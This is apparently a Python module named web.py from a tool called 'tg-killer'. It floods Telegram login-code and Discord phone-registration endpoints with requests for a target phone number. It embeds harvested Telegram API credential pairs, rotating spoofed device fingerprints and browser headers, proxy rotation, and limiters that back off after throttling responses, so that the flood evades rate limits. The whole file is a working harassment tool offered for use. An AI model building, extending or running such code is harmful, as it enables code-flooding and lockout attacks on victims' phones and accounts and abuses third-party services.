# -*- coding: utf-8 -*-
"""web.py — данные, отпечатки, прокси, лимиты и веб-фаза tg-killer."""
import asyncio
import json
import os
import random
import re
import string
import time
from collections import Counter
from urllib.parse import urlsplit

HERE = os.path.dirname(os.path.abspath(__file__))

# api_id:api_hash, прошедшие проверку sendCode + cancelCode на реальном аккаунте
VERIFIED_PAIRS = [
    (2040, "b18441a1ff607e10a989891a5462e627"),
    (5, "1c5c96d5edd401b1ed40db3fb5633e2d"),
    (2496, "8da85b0d5bfe62527e5b244c209159c3"),
    (2834, "68875f756c9b437a8b916ca3de215815"),
    (16623, "8c9dbfe58437d1739540f5d53c72ae4b"),
    (11535358, "33d372962fadb01df47e6ceed4e33cd6"),
]
BUILTIN_PAIR = (38453827, "06b91dd95ba4ebbb378c4ab32b0e944b")

DCS = {
    1: ("149.154.175.53", 443),
    2: ("149.154.167.51", 443),
    3: ("149.154.175.100", 443),
    4: ("149.154.167.91", 443),
    5: ("91.108.56.130", 443),
}

# Подтверждённые контрактом эндпоинты (v=1); при наличии services.json берётся он
DEFAULT_SERVICES = [
    {"url": "https://my.telegram.org/auth/send_password", "method": "POST",
     "tag": "mytg", "kind": "form", "form": {"phone": "+{ph}"}},
    {"url": "https://my.telegram.org/auth/login", "method": "POST",
     "tag": "mytg", "kind": "form",
     "form": {"phone": "+{ph}", "random_hash": "{rand6}", "password": "{pass}"}},
    {"url": "https://discord.com/api/v9/auth/register/phone", "method": "POST",
     "tag": "register", "kind": "json", "json": {"phone": "+{ph}"}},
]

# (device_model, system_version, app_version, lang_code, system_lang_code, platform)
FP_TABLE = [
    ("iPhone 17 Pro", "iOS 26.1", "12.5.1", "ru", "ru-RU", "ios"),
    ("iPhone 16 Pro", "iOS 26.0", "12.5.0", "en", "en-US", "ios"),
    ("iPhone 15 Pro Max", "iOS 18.6.2", "12.4.3", "ru", "ru-RU", "ios"),
    ("SM-S931B (Galaxy S25)", "Android 16", "12.5.2", "ru", "ru-RU", "android"),
    ("SM-S918B (Galaxy S23 Ultra)", "Android 15", "12.5.0", "uk", "uk-UA", "android"),
    ("Pixel 9 Pro", "Android 16", "12.5.1", "en", "en-US", "android"),
    ("RMX3851 (Realme GT6)", "Android 15", "12.3.1", "en", "en-US", "android"),
    ("Telegram Desktop", "Windows 11", "6.4.2", "ru", "ru-RU", "desktop"),
    ("Telegram Desktop", "Windows 10", "6.3.10", "uk", "uk-UA", "desktop"),
    ("Telegram for macOS", "macOS 15.4", "12.5", "ru", "ru-RU", "macos"),
]

PLATFORM_BY_API_ID = {
    1: "ios", 8: "ios", 10840: "ios", 2834: "macos",
    4: "android", 5: "android", 6: "android", 9: "android",
    21724: "android", 11535358: "android", 16623: "android",
    2040: "desktop", 17349: "desktop", 2496: "desktop", 2899: "desktop",
}

# (ua, kind, major, platform, mobile)
UA_TEMPLATES = [
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.7499.41 Safari/537.36", "chrome", "143", "Windows", False),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.7444.60 Safari/537.36", "chrome", "142", "Windows", False),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.7499.41 Safari/537.36", "chrome", "143", "macOS", False),
    ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.7390.55 Safari/537.36", "chrome", "141", "Linux", False),
    ("Mozilla/5.0 (Linux; Android 16; Pixel 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.7444.60 Mobile Safari/537.36", "chrome", "142", "Android", True),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.7499.41 Safari/537.36 Edg/143.0.3650.49", "edge", "143", "Windows", False),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0", "firefox", "146", "Windows", False),
    ("Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1", "safari", "26", "iOS", True),
]

_NAMES = ["Ivan", "Igor", "Dmitriy", "Aleksey", "Sergey", "Oleg", "Alexander",
          "Nikita", "Artem", "Vladimir", "Anna", "Irina", "Marina", "Pavel"]
_SURNAMES = ["Petrov", "Sokolov", "Ivanov", "Smirnov", "Kuznetsov", "Volkov", "Morozov"]
_DOMAINS = ["gmail.com", "mail.ru", "yandex.ru", "outlook.com"]


def load_pairs(path=None):
    """api_id:api_hash из аргумента, api_pairs.txt или встроенного списка."""
    pairs = list(VERIFIED_PAIRS)
    for p in (path, os.path.join(HERE, "api_pairs.txt")):
        if not p or not os.path.exists(p):
            continue
        try:
            with open(p, "r", encoding="utf-8-sig", errors="ignore") as f:
                for line in f:
                    line = line.split("#", 1)[0].strip()
                    if not line:
                        continue
                    parts = line.replace(":", " ").split()
                    if len(parts) == 2 and parts[0].isdigit() and len(parts[1]) == 32:
                        pairs.append((int(parts[0]), parts[1].lower()))
        except OSError:
            pass
    if BUILTIN_PAIR not in pairs:
        pairs.append(BUILTIN_PAIR)
    seen, out = set(), []
    for p in pairs:
        if p not in seen:
            seen.add(p)
            out.append(p)
    return out


def load_services(path=None):
    p = path or os.path.join(HERE, "services.json")
    if os.path.exists(p):
        try:
            data = json.loads(open(p, "r", encoding="utf-8").read())
            if isinstance(data, list) and data:
                return [s for s in data if str(s.get("url", "")).startswith("https://")]
        except (OSError, ValueError):
            pass
    return [dict(s) for s in DEFAULT_SERVICES]


def ua_entry():
    u, kind, major, plat, mobile = random.choice(UA_TEMPLATES)
    return {"ua": u, "kind": kind, "major": major, "platform": plat, "mobile": mobile}


def ua():
    return ua_entry()["ua"]


def new_fingerprint(api_id=None, platform=None):
    plat = platform or PLATFORM_BY_API_ID.get(api_id)
    rows = [r for r in FP_TABLE if plat is None or r[5] == plat] or FP_TABLE
    dev, sysv, appv, lang, syslang, _ = random.choice(rows)
    return {"device_model": dev, "system_version": sysv, "app_version": appv,
            "lang_code": lang, "system_lang_code": syslang}


def phone_pack(raw):
    """Варианты форматирования номера + случайные поля для подстановок."""
    d = re.sub(r"\D", "", raw)
    nat = d[-10:] if len(d) >= 10 else d
    cc = d[:-len(nat)] if len(d) > len(nat) else "7"
    if not cc.isdigit() or len(cc) > 3:
        cc = "7"
    a, b, c, dd = nat[:3], nat[3:6], nat[6:8], nat[8:10]
    alpha = string.ascii_letters + string.digits
    return {
        "ph": cc + nat, "cc": cc, "p9": nat,
        "ph_compact": f"+{cc}{nat}",
        "ph_br": f"+7({a}){b}-{c}-{dd}" if cc == "7" else f"+{cc}{nat}",
        "ph_spacy": f"7 {a} {b}-{c}-{dd}" if cc == "7" else f"+{cc} {nat}",
        "ph_dash": f"+{cc}-{nat}",
        "name": f"{random.choice(_NAMES)} {random.choice(_SURNAMES)}",
        "pass": "".join(random.choices(alpha, k=12)),
        "email": f"user{random.randint(100000, 999999)}@{random.choice(_DOMAINS)}",
        "rand6": "".join(random.choices(string.digits, k=6)),
        "rand5": "".join(random.choices(string.digits, k=5)),
    }


def headers_for(entry, host, method="POST", json_body=False, extra=None):
    """Согласованный набор заголовков из одной UA-записи."""
    h = {
        "User-Agent": entry["ua"],
        "Accept": "application/json, text/plain, */*" if json_body else "*/*",
        "Accept-Language": random.choice(["en-US,en;q=0.9", "ru-RU,ru;q=0.9,en;q=0.8", "uk-UA,uk;q=0.9,en;q=0.8"]),
        "Accept-Encoding": "gzip, deflate",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": random.choice(["same-origin", "same-site", "cross-site"]),
        "Referer": f"https://{host}/",
    }
    if method.upper() != "GET":
        h["Origin"] = f"https://{host}"
    if entry["kind"] == "chrome":
        m = entry["major"]
        h["sec-ch-ua"] = f'"Chromium";v="{m}", "Google Chrome";v="{m}", "Not)A;Brand";v="99"'
    elif entry["kind"] == "edge":
        m = entry["major"]
        h["sec-ch-ua"] = f'"Microsoft Edge";v="{m}", "Chromium";v="{m}", "Not)A;Brand";v="99"'
    if "sec-ch-ua" in h:
        h["sec-ch-ua-mobile"] = "?1" if entry["mobile"] else "?0"
        if entry["platform"]:
            h["sec-ch-ua-platform"] = f'"{entry["platform"]}"'
    if extra:
        h.update(extra)
    return h


class ProxyPool:
    """Пул HTTP-прокси для aiohttp и SOCKS/MTProxy для Telethon."""

    def __init__(self, path=None):
        self.http = []
        self.socks = []
        self.mt = []
        self.dead = set()
        self._load(path or os.path.join(HERE, "proxy_cache.json"))

    def _load(self, path):
        if not os.path.exists(path):
            return
        try:
            data = json.loads(open(path, "r", encoding="utf-8").read())
        except (OSError, ValueError):
            return
        for row in data.get("http", []) or []:
            if isinstance(row, (list, tuple)) and len(row) >= 3:
                self.http.append(("http", str(row[0]), int(row[1]),
                                  row[2] if len(row) > 2 else None))
        for row in data.get("mt", []) or []:
            if isinstance(row, (list, tuple)) and len(row) >= 3:
                self.mt.append((str(row[0]), int(row[1]), str(row[2])))
        for raw in data.get("socks", []) or []:
            if isinstance(raw, str):
                m = re.match(r"(socks[45])://(?:([^:]+):([^@]+)@)?([^:]+):(\d+)", raw)
                if m:
                    self.socks.append((m.group(1), m.group(4), int(m.group(5)),
                                       m.group(2), m.group(3)))

    def __len__(self):
        return len(self.http) + len(self.socks) + len(self.mt)

    def pick_http(self):
        alive = [p for p in self.http if p not in self.dead]
        return random.choice(alive) if alive else None

    def pick_mt(self):
        alive = [p for p in self.mt if p not in self.dead]
        return random.choice(alive) if alive else None

    def pick_any(self):
        alive = [p for p in (self.socks + self.http) if p not in self.dead]
        return random.choice(alive) if alive else None

    def report(self, item, ok):
        if not ok:
            self.dead.add(item)
        else:
            self.dead.discard(item)

    def http_url(self):
        p = self.pick_http()
        if not p:
            return None
        auth = f"{p[3]}:{p[4]}@" if len(p) > 4 and p[3] else ""
        return f"http://{auth}{p[1]}:{p[2]}"


class AdaptiveLimiter:
    """AIMD-лимит параллельных задач с кулдауном на флуде."""

    def __init__(self, initial=8, min_limit=1, max_limit=48):
        self.limit = float(min(max(initial, min_limit), max_limit))
        self.min_limit = float(min_limit)
        self.max_limit = float(max_limit)
        self.cooldown_until = 0.0
        self.sem = asyncio.Semaphore(max(1, int(self.limit)))

    def _resize(self):
        target = max(1, int(self.limit))
        while self.sem._value < target:
            self.sem.release()
        while self.sem._value > target:
            if not self.sem.acquire(blocking=False):
                break

    async def acquire(self):
        await self.sem.acquire()
        while time.monotonic() < self.cooldown_until:
            await asyncio.sleep(0.2)

    def release(self, ok=True, flood=False):
        if flood:
            self.limit = max(self.min_limit, self.limit * 0.6)
            self.cooldown_until = time.monotonic() + 3.0
        elif ok:
            self.limit = min(self.max_limit, self.limit + 0.5)
        else:
            self.limit = max(self.min_limit, self.limit * 0.75)
        self._resize()
        self.sem.release()


class HostGate:
    """Ограничение параллелизма на хост + пауза после 429/503."""

    def __init__(self, limit=6):
        self.limit = max(1, limit)
        self.sems = {}
        self.cooldown = {}

    def _sem(self, host):
        if host not in self.sems:
            self.sems[host] = asyncio.Semaphore(self.limit)
        return self.sems[host]

    async def acquire(self, host):
        sem = self._sem(host)
        await sem.acquire()
        while True:
            left = self.cooldown.get(host, 0) - time.monotonic()
            if left <= 0:
                return
            await asyncio.sleep(min(left, 0.5))

    def release(self, host, status=0):
        if status in (429, 503):
            self.cooldown[host] = time.monotonic() + 5.0
        self._sem(host).release()


class ServiceBarrage:
    """Веб-фаза: запросы по каталогу сервисов с персональными заголовками."""

    def __init__(self, phone, services=None, proxy_pool=None, host_limit=6, timeout=12):
        self.phone = phone
        self.services = services or load_services()
        self.pool = proxy_pool or ProxyPool()
        self.gate = HostGate(host_limit)
        self.limiter = AdaptiveLimiter(max(2, min(16, len(self.services) * 2)))
        self.timeout = timeout
        self.stats = Counter()

    def _fill(self, obj, pack):
        if isinstance(obj, str):
            for k, v in pack.items():
                obj = obj.replace("{" + k + "}", str(v))
            return obj
        if isinstance(obj, dict):
            return {k: self._fill(v, pack) for k, v in obj.items()}
        if isinstance(obj, list):
            return [self._fill(v, pack) for v in obj]
        return obj

    async def _hit(self, session, svc):
        url = svc["url"]
        host = urlsplit(url).netloc
        pack = phone_pack(self.phone)
        method = str(svc.get("method", "POST")).upper()
        entry = ua_entry()
        extra = svc.get("extra") or {}
        h = headers_for(entry, host, method, svc.get("kind") == "json", extra)
        body = self._fill(svc.get("json" if svc.get("kind") == "json" else "form", {}), pack)
        await self.gate.acquire(host)
        status, note = 0, ""
        try:
            kw = {"headers": h, "timeout": self.timeout, "allow_redirects": False}
            if method == "GET":
                kw["params"] = body
            elif svc.get("kind") == "json":
                kw["json"] = body
            else:
                kw["data"] = body
            async with session.request(method, url, **kw) as r:
                status = r.status
                text = (await r.text(errors="ignore"))[:200]
                ok = 200 <= status < 400
                self.stats["ok" if ok else "http"] += 1
                note = f"{status} {text[:60]}"
                return {"status": "ok" if ok else "http", "detail": f"{method} {url} -> {note}", "http": status}
        except Exception as e:
            self.stats["net"] += 1
            return {"status": "net", "detail": f"{method} {url} -> {type(e).__name__}: {e}", "http": 0}
        finally:
            self.gate.release(host, status)

    async def run(self, rounds=1, workers=8, on_event=None):
        sem = asyncio.Semaphore(max(1, workers))
        proxy = self.pool.http_url()

        async def worker_task(svc):
            async with sem:
                await self.limiter.acquire()
                try:
                    res = await self._hit(session, svc)
                    self.limiter.release(res["status"] == "ok")
                    if on_event:
                        on_event(res)
                    return res
                except Exception:
                    self.limiter.release(False)
                    return None

        connector = None
        try:
            from aiohttp import TCPConnector, ClientSession
            connector = TCPConnector(limit=max(4, workers * 2), ssl=False)
            async with ClientSession(connector=connector, proxy=proxy) as session:
                tasks = []
                for _ in range(max(1, rounds)):
                    tasks.extend(worker_task(s) for s in self.services)
                return [r for r in await asyncio.gather(*tasks, return_exceptions=True) if isinstance(r, dict)]
        finally:
            if connector is not None:
                await connector.close()

    def dry_run(self, rounds=1):
        out = []
        for _ in range(max(1, rounds)):
            pack = phone_pack(self.phone)
            for s in self.services:
                out.append({"url": self._fill(s["url"], pack), "method": s.get("method", "POST"),
                            "tag": s.get("tag", ""), "body": self._fill(s.get("form", s.get("json", {})), pack),
                            "ua": ua_entry()["ua"]})
        return out
